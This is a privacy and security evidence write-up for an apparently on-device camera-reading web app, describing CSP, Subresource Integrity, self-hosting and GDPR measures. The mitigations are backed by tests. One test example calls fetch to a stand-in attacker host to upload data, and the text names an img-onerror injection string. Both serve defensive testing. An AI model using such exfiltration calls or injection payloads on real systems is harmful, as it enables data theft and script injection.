# Privacy and security: evidence

Three risks specific to this app, each with the mitigation built into the code
and how it is evidenced. Threat categories follow STRIDE (Microsoft); likelihood
and impact use a 1 to 5 scale (1 = very low, 5 = very high).

## 1. Camera images leaving the phone (Information disclosure)

**Why it matters here.** Users point the camera at letters, medicine boxes,
bank cards and their homes. The pitch promised private, on-device processing.

| | Before mitigation | After |
|---|---|---|
| Likelihood | 3: any analytics, cloud AI call or compromised script could upload frames | 1 |
| Impact | 5: personal documents and the home exposed | 5 |

**Mitigations.**
- All image analysis (quality checks, OCR, object detection, colour) runs in the
  browser. No server-side component exists.
- A **Content Security Policy** (`index.html`, first `<meta>`) only allows network
  connections to this site and Google's model storage (`connect-src 'self'
  https://storage.googleapis.com`). Even injected or compromised code cannot
  send a frame anywhere else. The browser enforces this, not the app's own code.
- Frames are kept in memory only and overwritten on each frame. Nothing is
  stored. The camera is released when the app goes into the background.

**Evidence.**
- `tests/browser/e2e.py` "no network requests while reading the camera": records
  every request while a label is read. Result: none.
- `tests/browser/e2e.py` "security policy blocks uploading to another site": tries
  `fetch('https://attacker.example/upload', ...)` from inside the page. The browser
  blocks it and reports a `connect-src` violation.
- Manual: Chrome DevTools > Network while using the app (screenshot for the report).

## 2. Tampered or malicious third-party code (Tampering / supply chain)

**Why it matters here.** The app depends on large libraries (TensorFlow.js,
Tesseract.js). The previous version loaded them from a public CDN, so a
compromised CDN or package could run code with camera access.

| | Before mitigation | After |
|---|---|---|
| Likelihood | 2: supply-chain attacks on npm and CDNs do happen | 1 |
| Impact | 5: full control of the page, including the camera stream | 5 |

**Mitigations.**
- Libraries are **self-hosted** in `vendor/` at pinned versions (tfjs 4.22.0,
  coco-ssd 2.2.3, ppu-paddle-ocr 6.12.0, onnxruntime-web 1.31.1, tesseract.js
  7.0.0), not loaded from a CDN. The PaddleOCR library would by default fetch its
  WebAssembly runtime from a public CDN; the bundle (`tools/paddle-bundle/`) points
  it at this site instead, and the models are served from `vendor/paddle/models/`.
- **Subresource Integrity**: every `<script>` has a SHA-384 hash
  (`tools/update_sri.js`). The browser refuses to run a file that does not match.
- CSP `script-src 'self' 'wasm-unsafe-eval'`: no inline scripts, no `eval`, no
  scripts from other sites. (`wasm-unsafe-eval` is needed to compile the OCR
  engine's WebAssembly; it does not allow JavaScript `eval`.)
- The policy was kept strict even when it broke something: TensorFlow.js's
  bundled regenerator-runtime falls back to `Function(...)` (a form of eval) and
  was blocked. Instead of adding `'unsafe-eval'`, a two-line shim
  (`src/csp-shim.js`) declares the global it needs, so no eval happens.
- Text read from the camera is shown with `textContent`, never as HTML, so a
  sign that "says" `<img onerror=...>` cannot run code.

**Evidence.**
- `tests/sri.test.js` (runs in CI): fails if any script lacks a hash, a hash is
  out of date, a script comes from another site, or the CSP allows inline code
  or `eval`.
- `tests/browser/e2e.py` "security policy blocks injected inline scripts" and
  "object detection engine (TensorFlow.js) runs under the strict policy".

**Residual risk.** The OCR WebAssembly files and models are loaded by the
libraries themselves, so SRI does not cover them; the CSP still limits them to
this site. Object-detection weights come from Google's storage, so a future version
should self-host them too.

## 3. Voice recordings processed by the browser maker (Information disclosure, accepted for the PoC)

**Why it matters here.** Spoken questions use the browser's Web Speech API. In
Chrome this sends the audio of the question (not camera images) to Google for
recognition.

| | Rating |
|---|---|
| Likelihood | 5: it happens every time voice input is used in Chrome |
| Impact | 2: the question ("what's the date on this?") is low-sensitivity, but it is still voice data |

**Decision: accepted for the proof of concept, with mitigations.**
- Clear disclosure in Settings > Privacy, in plain language.
- Two alternatives that send nothing: the quick-question buttons and the
  typed question box.
- Production plan: on-device speech recognition (for example a small Whisper
  model running in the browser, or the phone's own offline recogniser), so no
  audio leaves the phone.

**Evidence.** Screenshot of the Settings privacy text (`docs/evidence/app-settings.png`);
`tests/browser/e2e.py` asks every question through the buttons with no network
requests.

## Data protection notes (UK GDPR)

- No personal data is collected, stored or transmitted by the app. There are no
  accounts, analytics or cookies.
- Settings (screen-reader mode, speaking speed) are stored only in the phone's
  own browser storage.
- Data minimisation is the design: frames are analysed and discarded.
